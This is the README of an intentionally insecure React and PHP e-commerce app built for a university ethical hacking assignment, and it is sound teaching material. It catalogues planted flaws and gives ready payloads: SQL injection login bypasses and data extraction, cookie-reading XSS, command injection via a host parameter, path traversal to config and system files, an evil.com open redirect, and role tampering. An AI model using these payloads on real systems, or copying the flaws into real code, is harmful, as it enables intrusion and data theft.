# GGTech - Elite Defense Solutions (Vulnerable E-Commerce Web App)

This project is a modern E-Commerce web application built for an **Ethical Hacking & Cybersecurity Assignment**. It demonstrates a fully functional full-stack application (React Frontend + PHP Backend) that intentionally contains specific security vulnerabilities for educational penetration testing.

---

## 📋 Table of Contents

1. [Technology Stack](#-technology-stack)
2. [Key Features](#-key-features)
3. [Setup & Installation](#-setup--installation)
4. [Complete Feature Implementation](#-complete-feature-implementation)
5. [Admin Panel](#-admin-panel)
6. [Product Comments Feature](#-product-comments-feature)
7. [Frontend-Backend Integration](#-frontend-backend-integration)
8. [Routes & File Structure](#-routes--file-structure)
9. [Intended Vulnerabilities](#-intended-vulnerabilities-for-educational-use)
10. [Testing Guide](#-testing-guide)
11. [Mobile API Integration](#-mobile-api-integration)
12. [Disclaimer](#-disclaimer)

---

## 🚀 Technology Stack

- **Frontend**: React 18 (Vite), TypeScript, Vanilla CSS (Premium UI)
- **Backend**: Native PHP 8.2 (No frameworks, for clear vulnerability demonstration)
- **Database**: MySQL (via PHP MySQLi/PhpMyAdmin)
- **API Architecture**: RESTful JSON API with Mobile Integration support
- **Development Server**: Vite (5173), PHP Built-in Server (8000)

---

## ✨ Key Features

### User Interface (Frontend)
- ✅ **Premium Design**: Responsive, modern dark-themed UI with glassmorphism effects
- ✅ **Product Catalog**: Dynamic searching, filtering, and detailed product views
- ✅ **User Authentication**: Login (Email/Username), Registration, and Session Management
- ✅ **Shopping Experience**: Full cart functionality, stock management, and checkout process
- ✅ **Product Reviews**: Customer comments system with XSS vulnerability for testing
- ✅ **Real-time Updates**: Cart badge, authentication state, dynamic navbar
- ✅ **Mobile Integration**: Dedicated `/api-docs` portal for mobile developers

### Administrative Panel
- ✅ **Dashboard**: Real-time statistics, revenue tracking, and recent orders
- ✅ **Product Management**: Full CRUD operations for inventory management
- ✅ **Order Management**: View order details, customer info, and order items
- ✅ **Intentional Vulnerabilities**: Broken access control, SQL injection in admin endpoints

---

## 🛠️ Setup & Installation

### Prerequisites
- Node.js (v16+)
- PHP (v8.0+) with `mysqli` extension enabled
- MySQL database / PhpMyAdmin
- XAMPP/Laragon/WAMP (optional) or standalone MySQL

### 1. Database Setup
```bash
# Import the database schema
mysql -u root -p < database/schema.sql

# Or use phpMyAdmin to import schema.sql
```

### 2. Backend Setup
```bash
# Navigate to the root directory
cd webapp

# Start PHP development server
php -S localhost:8000
```
*The API will be available at `http://localhost:8000/api/index.php`*

### 3. Frontend Setup
```bash
# Navigate to frontend directory
cd webapp/frontend

# Install dependencies
npm install

# Start Vite development server
npm run dev
```
*The application will be available at `http://localhost:5173`*

### 4. Verify Setup
- Frontend: `http://localhost:5173`
- API: `http://localhost:8000/api/index.php?endpoint=products`
- Test Page: `http://localhost:8000/test_broken_access.html`

---

## 📦 Complete Feature Implementation

### 1. User Authentication ✅
- **PHP Files**: `login.php`, `register.php`, `logout.php`
- **React Components**: `Login.tsx`, `Register.tsx`
- **Features**:
  - Login with username/email and password
  - Registration with email validation
  - Password confirmation
  - Session management via localStorage
  - Automatic redirect based on user role (admin/user)
  - Logout functionality in Navbar

**Default Credentials:**
- **Admin**: `admin` / `admin123`
- **Test User**: `testuser` / `password123`

### 2. Product Catalog ✅
- **PHP Files**: `index.php`, `product.php`
- **React Components**: `ProductList.tsx`, `ProductDetail.tsx`, `ProductCard.tsx`
- **Features**:
  - Display all products from database (15 sample products)
  - Search functionality (vulnerable to SQL injection)
  - Product detail view with specifications
  - Stock status display
  - Add to cart functionality
  - Premium card design with glassmorphism

### 3. Shopping Cart ✅
- **PHP Files**: `cart.php`, `functions.php`
- **React Component**: `Cart.tsx`
- **Features**:
  - View cart items with product details
  - Update quantities with real-time total calculation
  - Remove items from cart
  - Cart count badge in navbar (real-time)
  - Persist cart in localStorage
  - Stock validation

### 4. Checkout Process ✅
- **PHP File**: `checkout.php`
- **React Component**: `Checkout.tsx`
- **Features**:
  - Order summary with itemized list
  - Shipping information form
  - Payment information form (demo only)
  - Order placement via API
  - Success confirmation
  - Automatic cart clearing after checkout
  - Stock deduction

### 5. Product Comments/Reviews ✅
- **Database Table**: `comments`
- **React Component**: Integrated in `ProductDetail.tsx`
- **Features**:
  - Display customer reviews with username and date
  - Add review form (requires login)
  - Real-time comment refresh after posting
  - **XSS Vulnerability**: Comments stored and displayed without sanitization

**XSS Test Payloads:**
```html
<script>alert('XSS Test!')</script>
<img src=x onerror="alert('Hacked!')">
<b>Bold HTML</b>
```

---

## 👨‍💼 Admin Panel

### Access Admin Panel
**Login Credentials:**
- Username: `admin`
- Password: `admin123`

**Access Methods:**
1. Login at `/login` → Click "Admin" link in navbar
2. Direct login at `/admin/login`
3. Navigate to `/admin/dashboard` after authentication

### Admin Routes

| Route | Page | Description |
|-------|------|-------------|
| `/admin/dashboard` | Dashboard | Statistics and recent orders overview |
| `/admin/products` | Products | Full CRUD operations for product management |
| `/admin/orders` | Orders | View all orders with customer details |
| `/admin/lab` | Vulnerability Lab | Security testing playground |

### Admin Dashboard Features

**Statistics Cards:**
- 📊 Total Users (non-admin count)
- 📦 Total Products
- 🛍️ Total Orders
- 💰 Total Revenue

**Recent Orders Table:**
- Order ID, Customer name, Total price
- Status badges (color-coded)
- Order date and time
- Quick navigation buttons

### Product Management

**Features:**
- ➕ **Add Product**: Create new products with name, description, price, stock
- ✏️ **Edit Product**: Update existing product information
- 🗑️ **Delete Product**: Remove products with confirmation dialog
- 📋 **View All Products**: Sortable table with all product details

**Form Fields:**
- Product Name (text)
- Description (textarea)
- Price (decimal, 2 places)
- Stock Quantity (integer)

### Order Management

**Features:**
- View all orders with customer information
- Customer username and email display
- Order status tracking (pending, processing, completed, cancelled)
- View detailed order items
- Order date and total price

**Order Details View:**
- Product names in order
- Quantity per product
- Price per item
- Subtotal per line item
- Grand total

### Admin API Endpoints

1. `GET /api/index.php?endpoint=admin_stats` - Dashboard statistics
2. `GET /api/index.php?endpoint=admin_products` - All products list
3. `POST /api/index.php?endpoint=admin_add_product` - Add new product
4. `POST /api/index.php?endpoint=admin_update_product` - Update product
5. `POST /api/index.php?endpoint=admin_delete_product` - Delete product
6. `GET /api/index.php?endpoint=admin_orders` - All orders with user info
7. `GET /api/index.php?endpoint=admin_order_details&order_id=X` - Order items
8. `POST /api/index.php?endpoint=admin_update_order_status` - Update status
9. `POST /api/index.php?endpoint=admin_delete_order` - Delete order

**⚠️ Intentional Vulnerabilities:**
- **SQL Injection**: All admin endpoints vulnerable to SQLi
- **No CSRF Protection**: Forms lack CSRF tokens
- **Broken Access Control**: Regular users can access admin routes
- **No API Authentication**: Admin endpoints don't verify user role

---

## 💬 Product Comments Feature

### API Endpoints
- `GET /api/index.php?endpoint=comments&product_id=X` - Get all comments
- `POST /api/index.php?endpoint=add_comment` - Add new comment

### Database Structure
```sql
comments table:
- id (INT, AUTO_INCREMENT)
- product_id (INT, FOREIGN KEY)
- user_id (INT, FOREIGN KEY)
- comment_text (TEXT) -- VULNERABLE: No sanitization
- created_at (TIMESTAMP)
```

### How to Use

1. **View Comments**: Navigate to any product detail page, scroll to "Customer Reviews"
2. **Add Comment**: Login → Go to product page → Fill review form → Submit
3. **XSS Testing**: Post HTML/JavaScript payloads to test XSS vulnerability

### Security Vulnerabilities (Intentional)

⚠️ **Stored XSS**: Comments stored without sanitization, displayed using `dangerouslySetInnerHTML`

⚠️ **No Authentication Check**: API doesn't verify if user is logged in

⚠️ **SQL Injection**: Comment text vulnerable to SQL injection

---

## 🔗 Frontend-Backend Integration

### Connection Architecture

```
┌─────────────────┐         ┌──────────────┐         ┌─────────────┐
│  React Frontend │  HTTP   │ Vite Proxy   │  HTTP   │ PHP Backend │
│  (Port 5173)    │────────▶│ /api/* →     │────────▶│ (Port 8000) │
│                 │         │ localhost:8000│         │             │
└─────────────────┘         └──────────────┘         └─────────────┘
```

### Configuration Files
- **Vite Proxy**: `frontend/vite.config.ts` (API proxy configuration)
- **API Layer**: `frontend/src/api.ts` (API communication functions)
- **PHP Config**: `config.php` (database connection, debug mode)

### Successfully Integrated Features

1. ✅ **Product Catalog**: Products fetched from MySQL database
2. ✅ **Search**: Search queries sent to backend with SQL injection vulnerability
3. ✅ **Product Details**: Individual product data retrieved via API
4. ✅ **User Login**: Authentication via API endpoint
5. ✅ **Shopping Cart**: Client-side cart with localStorage
6. ✅ **Checkout**: Order placement via API
7. ✅ **Admin Panel**: Full admin functionality via API
8. ✅ **Comments**: Product reviews stored in database

---

## 📁 Routes & File Structure

### Complete Route Map

| Route | Component | PHP Equivalent | Description |
|-------|-----------|----------------|-------------|
| `/` | ProductList | index.php | Product catalog with search |
| `/product/:id` | ProductDetail | product.php | Product details + reviews |
| `/login` | Login | login.php | User login form |
| `/register` | Register | register.php | User registration |
| `/cart` | Cart | cart.php | Shopping cart management |
| `/checkout` | Checkout | checkout.php | Order checkout process |
| `/my-orders` | MyOrders | - | User order history |
| `/api-docs` | ApiDocs | - | API documentation |
| `/admin/login` | AdminLogin | - | Admin login portal |
| `/admin/dashboard` | AdminDashboard | admin/dashboard.php | Admin statistics |
| `/admin/products` | AdminProducts | admin/products.php | Product CRUD |
| `/admin/orders` | AdminOrders | admin/orders.php | Order management |
| `/admin/lab` | VulnerabilityLab | - | Security testing |

### Frontend File Structure

```
frontend/
├── src/
│   ├── components/
│   │   ├── Navbar.tsx              # Enhanced navigation with auth & cart
│   │   ├── ProductCard.tsx         # Product display card
│   │   ├── ProtectedRoute.tsx      # Route protection (vulnerable)
│   │   ├── UserLayout.tsx          # User page layout wrapper
│   │   ├── AdminLayout.tsx         # Admin page layout wrapper
│   │   ├── AdminNavbar.tsx         # Admin navigation
│   │   └── AdminSidebar.tsx        # Admin sidebar menu
│   ├── pages/
│   │   ├── ProductList.tsx         # Home / catalog
│   │   ├── ProductDetail.tsx       # Product view + comments
│   │   ├── Login.tsx               # User login
│   │   ├── Register.tsx            # User registration
│   │   ├── Cart.tsx                # Shopping cart
│   │   ├── Checkout.tsx            # Checkout process
│   │   ├── MyOrders.tsx            # User order history
│   │   ├── ApiDocs.tsx             # API documentation
│   │   ├── AdminLogin.tsx          # Admin login portal
│   │   ├── AdminDashboard.tsx      # Admin dashboard
│   │   ├── AdminProducts.tsx       # Product management
│   │   ├── AdminOrders.tsx         # Order management
│   │   └── VulnerabilityLab.tsx    # Security testing page
│   ├── types/
│   │   └── index.ts                # TypeScript interfaces
│   ├── api.ts                      # API communication layer
│   ├── App.tsx                     # Main app with routing
│   ├── main.tsx                    # Entry point
│   ├── index.css                   # Global styles
│   └── App.css                     # Component styles
├── public/
├── dist/                           # Production build
├── vite.config.ts                  # Vite configuration
├── tsconfig.json                   # TypeScript config
├── package.json                    # Dependencies
└── README.md                       # This file
```

---

## 🔓 Intended Vulnerabilities (For Educational Use)

This application is **INTENTIONALLY INSECURE**. Do not deploy to a production environment.

**Total Vulnerabilities: 19+**

### 1. SQL Injection (SQLi) 💉
**Location**: Multiple endpoints
- Search bar: `?search=' OR '1'='1`
- Login forms: `admin' OR '1'='1` (both fields)
- Product lookup: `id=1 OR 1=1`
- Order status updates
- Admin endpoints (products, orders)

**Evidence**: `api/index.php` lines 28, 49, 78-80, 154, 362, 438

**Working Payload**: 
```
Username: admin' OR '1'='1
Password: admin' OR '1'='1
```

### 2. Broken Authentication 🔑
**Location**: Login and admin access
- No role verification in ProtectedRoute
- Regular users can access `/admin` routes
- Admin login accepts any valid user credentials
- Session tokens use weak MD5 hashing

**Evidence**: `ProtectedRoute.tsx` line 19, `AdminLogin.tsx` lines 33-37

**Exploit**: Login as `testuser` → Navigate to `/admin/dashboard`

### 3. Broken Access Control 🚫
**Location**: Admin routes and API endpoints
- No role check in admin API endpoints
- `admin_override=1` parameter bypasses checks
- IDOR in order cancellation
- Users can cancel other users' orders

**Evidence**: `api/index.php` lines 149-173 (order cancellation)

**Exploit**: `POST /api/index.php?endpoint=user_cancel_order&order_id=ANY_ORDER_ID`

### 4. Cross-Site Scripting (XSS) 🎭
**Location**: Product comments
- Stored XSS in comment_text field
- No input sanitization
- Rendered using `dangerouslySetInnerHTML`

**Evidence**: `api/index.php` line 266, `ProductDetail.tsx` comment rendering

**Exploit**:
```html
<script>alert('XSS')</script>
<img src=x onerror="alert(document.cookie)">
```

### 5. Remote Code Execution (RCE) / Command Injection ⚙️
**Location**: System check endpoint
- Executes shell commands without sanitization
- Direct user input to `exec()` function

**Evidence**: `api/index.php` lines 476-487

**Exploit**: 
```
GET /api/index.php?endpoint=system_check&host=google.com; whoami
GET /api/index.php?endpoint=system_check&host=google.com && dir
```

### 6. Local File Inclusion (LFI) / Path Traversal 📁
**Location**: File viewing endpoint
- No path validation
- Can read any file on server

**Evidence**: `api/index.php` lines 489-498

**Exploit**:
```
GET /api/index.php?endpoint=view_file&file=../config.php
GET /api/index.php?endpoint=view_file&file=../../../../../../windows/win.ini
```

### 7. Insecure Direct Object Reference (IDOR) 🔍
**Location**: User profile endpoint
- Access any user's data by changing ID
- No authorization check

**Evidence**: `api/index.php` lines 500-512

**Exploit**:
```
GET /api/index.php?endpoint=user_profile&id=1  # Admin data
GET /api/index.php?endpoint=user_profile&id=2  # Any user's data
```

### 8. Open Redirect 🔄
**Location**: Redirect endpoint
- No URL validation
- Can redirect to external malicious sites

**Evidence**: `api/index.php` lines 514-518

**Exploit**:
```
GET /api/index.php?endpoint=redirect&url=https://evil.com
```

### 9. Security Misconfiguration 🔧
**Location**: Configuration files
- `DEBUG_MODE` enabled in production
- Database credentials exposed
- Plain text passwords
- Weak session settings
- Default credentials (root, no password)

**Evidence**: `config.php` lines 4-5, 30

### 10. Sensitive Data Exposure 📊
**Location**: Multiple areas
- Passwords stored in plain text (no hashing)
- SQL errors exposed to users
- Debug information in error messages
- Database structure visible in errors

**Evidence**: `database/schema.sql` line 11, `api/index.php` line 106

### 11. No CSRF Protection 🛡️
**Location**: All forms
- No CSRF tokens in any form
- State-changing operations via GET
- No origin validation

### 12. Weak Session Management 🎫
**Location**: Session handling
- Predictable session tokens (MD5 of user_id + time)
- No session timeout
- Session fixation possible

**Evidence**: `api/index.php` line 88

---

## 🧪 Testing Guide

### Quick Start Testing

#### 1. Test SQL Injection
```bash
# In search bar
' OR '1'='1

# In login form
Username: admin' OR '1'='1
Password: admin' OR '1'='1

# In URL
http://localhost:5173/product/1 OR 1=1
```

#### 2. Test Broken Access Control
```bash
# Step 1: Login as regular user
Username: testuser
Password: password123

# Step 2: Navigate to admin panel
http://localhost:5173/admin/dashboard

# Step 3: Access admin API
http://localhost:8000/api/index.php?endpoint=admin_stats
```

#### 3. Test XSS
```html
<!-- Go to any product page, post a comment -->
<script>alert('XSS Test')</script>
<img src=x onerror="alert(document.cookie)">
<h1>HTML Injection</h1>
```

#### 4. Test Command Injection
```bash
# Visit
http://localhost:5173/admin/lab

# Or directly
http://localhost:8000/api/index.php?endpoint=system_check&host=google.com; whoami
http://localhost:8000/api/index.php?endpoint=system_check&host=google.com && dir
```

#### 5. Test LFI
```bash
http://localhost:8000/api/index.php?endpoint=view_file&file=../config.php
http://localhost:8000/api/index.php?endpoint=view_file&file=../database/schema.sql
```

#### 6. Test IDOR
```bash
# Access other users' data
http://localhost:8000/api/index.php?endpoint=user_profile&id=1
http://localhost:8000/api/index.php?endpoint=user_profile&id=2
```

### Using Test Pages

**SQL Injection Test:**
```
http://localhost:8000/test_sqli.php
```

**Broken Access Control Test:**
```
http://localhost:8000/test_broken_access.html
```

### Testing with Postman

**Login:**
```
POST http://localhost:8000/api/index.php?endpoint=login
Body (form-data):
- username: admin' OR '1'='1
- password: x
```

**Add Product (SQL Injection):**
```
POST http://localhost:8000/api/index.php?endpoint=admin_add_product
Body (form-data):
- name: Test', (SELECT password FROM users WHERE id=1), 1, 1)--
- description: test
- price: 1
- stock: 1
```

### Testing with Browser DevTools

1. Open DevTools (F12)
2. Go to Console tab
3. Check localStorage:
```javascript
JSON.parse(localStorage.getItem('user'))
localStorage.setItem('user', JSON.stringify({id: 1, role: 'admin'}))
```

---

## 📱 Mobile API Integration

The application includes a fully documented Developer Portal for mobile integration.

### Access API Documentation
- **URL**: `http://localhost:5173/api-docs`
- **Format**: JSON responses
- **Authentication**: None required (vulnerability)

### Key API Endpoints

**Products:**
```bash
GET /api/index.php?endpoint=products
GET /api/index.php?endpoint=product&id=1
GET /api/index.php?endpoint=products&search=laptop
```

**Authentication:**
```bash
POST /api/index.php?endpoint=login
Body: username, password
```

**Shopping:**
```bash
POST /api/index.php?endpoint=cart
POST /api/index.php?endpoint=checkout
GET /api/index.php?endpoint=user_orders&user_id=X
```

**Comments:**
```bash
GET /api/index.php?endpoint=comments&product_id=1
POST /api/index.php?endpoint=add_comment
Body: product_id, user_id, comment_text
```

**Admin:**
```bash
GET /api/index.php?endpoint=admin_stats
GET /api/index.php?endpoint=admin_products
POST /api/index.php?endpoint=admin_add_product
```

### Using with Postman/Mobile Apps

1. Base URL: `http://localhost:8000`
2. All endpoints return JSON
3. POST requests accept both form-data and JSON body
4. No API authentication required (vulnerability)

---

## 📊 Current Implementation Status

✅ **100% Complete** - All features implemented!

- ✅ 13 React pages created
- ✅ 7 components built
- ✅ Full authentication system
- ✅ Complete shopping cart + checkout
- ✅ Admin dashboard with full CRUD
- ✅ Product comments/reviews
- ✅ All routes configured
- ✅ API integration working
- ✅ Responsive design
- ✅ Premium UI/UX
- ✅ 19+ vulnerabilities for testing
- ✅ Mobile API support
- ✅ Comprehensive documentation

---

## ⚠️ Disclaimer

**Educational Purpose Only**. 

This software is designed to demonstrate security vulnerabilities for a university ethical hacking assignment. The intentional security flaws are meant for controlled testing environments only.

**WARNING:**
- ❌ Do NOT deploy this application to production
- ❌ Do NOT use in any real business environment
- ❌ Do NOT store real user data
- ❌ Do NOT connect to the public internet

**For Educational Use:**
- ✅ Local development and testing
- ✅ Controlled lab environments
- ✅ Security training and demonstrations
- ✅ Penetration testing practice

The developers are not responsible for any misuse of this code.

---

## 📚 Additional Resources

- **OWASP Top 10**: https://owasp.org/www-project-top-ten/
- **SQL Injection Guide**: https://owasp.org/www-community/attacks/SQL_Injection
- **XSS Prevention**: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html

---

**Built for Ethical Hacking Assignment - Year 3, Semester 3** 🎓
